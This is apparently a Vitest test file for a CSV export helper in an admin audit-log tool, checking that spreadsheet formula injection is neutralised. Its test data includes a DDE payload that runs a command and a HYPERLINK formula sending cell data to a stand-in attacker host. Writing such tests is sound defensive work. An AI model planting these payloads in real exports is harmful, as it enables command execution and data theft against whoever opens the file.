import { describe, expect, it } from 'vitest';
import { csvField, csvRow } from '../../src/routes/(admin)/admin/audit/export/csv';

// The chain this defends — a hostile User-Agent arriving at an unauthenticated
// surface and reaching the file an auditor opens — is driven end to end in
// tests/integration/audit-export.test.ts. This file pins the rule itself, which
// is the half that has cases a round-trip through Postgres cannot afford.
describe('csvField', () => {
	it('quotes every field and doubles an embedded quote', () => {
		expect(csvField('plain')).toBe('"plain"');
		expect(csvField('with,comma')).toBe('"with,comma"');
		expect(csvField('say "hi"')).toBe('"say ""hi"""');
		expect(csvField(null)).toBe('""');
	});

	// Each of these opens as a formula in Excel when the field's quotes come
	// off. `-` and `@` are the two that get forgotten: a leading minus is read
	// as negation, and `@` resolves as a function reference.
	it.each([
		['=', '=1+1'],
		['+', '+1+1'],
		['-', '-1+1'],
		['@', '@SUM(A1)'],
		['tab', '\t=1+1'],
		['carriage return', '\r=1+1'],
		['DDE payload', "=cmd|'/c calc'!A0"]
	])('neutralises a value leading with %s', (_name, value) => {
		expect(csvField(value)).toBe(`"'${value}"`);
	});

	// Kept out of the table above because its own quotes are doubled too, which
	// the table's expectation cannot express — and that composition is the point
	// worth having a case for.
	it('neutralises a hyperlink exfiltration payload', () => {
		expect(csvField('=HYPERLINK("https://attacker.example/?"&A1,"click")')).toBe(
			'"\'=HYPERLINK(""https://attacker.example/?""&A1,""click"")"'
		);
	});

	// The guard reads the first character only. A value that merely *contains*
	// one of these is not a formula and must not be altered — a User-Agent with
	// an embedded `+` is ordinary, and mangling it would corrupt the record for
	// no gain.
	it('leaves a trigger character alone anywhere but the front', () => {
		expect(csvField('Mozilla/5.0 (X11; Linux x86_64)=not-a-formula')).toBe(
			'"Mozilla/5.0 (X11; Linux x86_64)=not-a-formula"'
		);
		expect(csvField('a+b')).toBe('"a+b"');
		expect(csvField('user@example.test')).toBe('"user@example.test"');
	});

	// What the export actually emits in its other nine columns, so the guard is
	// shown to cost the ordinary row nothing.
	it('leaves the export’s own column values untouched', () => {
		expect(csvField('1042')).toBe('"1042"');
		expect(csvField('2026-09-08T06:45:37.362043Z')).toBe('"2026-09-08T06:45:37.362043Z"');
		expect(csvField('subscription.requested')).toBe('"subscription.requested"');
		expect(csvField('{"topicCount": 1}')).toBe('"{""topicCount"": 1}"');
	});

	// The prefix goes inside the quotes, and the quote-doubling still applies to
	// the value after it — the two rules compose rather than one replacing the
	// other.
	it('applies both rules to a value needing both', () => {
		expect(csvField('="a"')).toBe('"\'=""a"""');
	});
});

describe('csvRow', () => {
	it('joins guarded fields with commas', () => {
		expect(csvRow(['seq', '=1+1', null])).toBe('"seq","\'=1+1",""');
	});
});
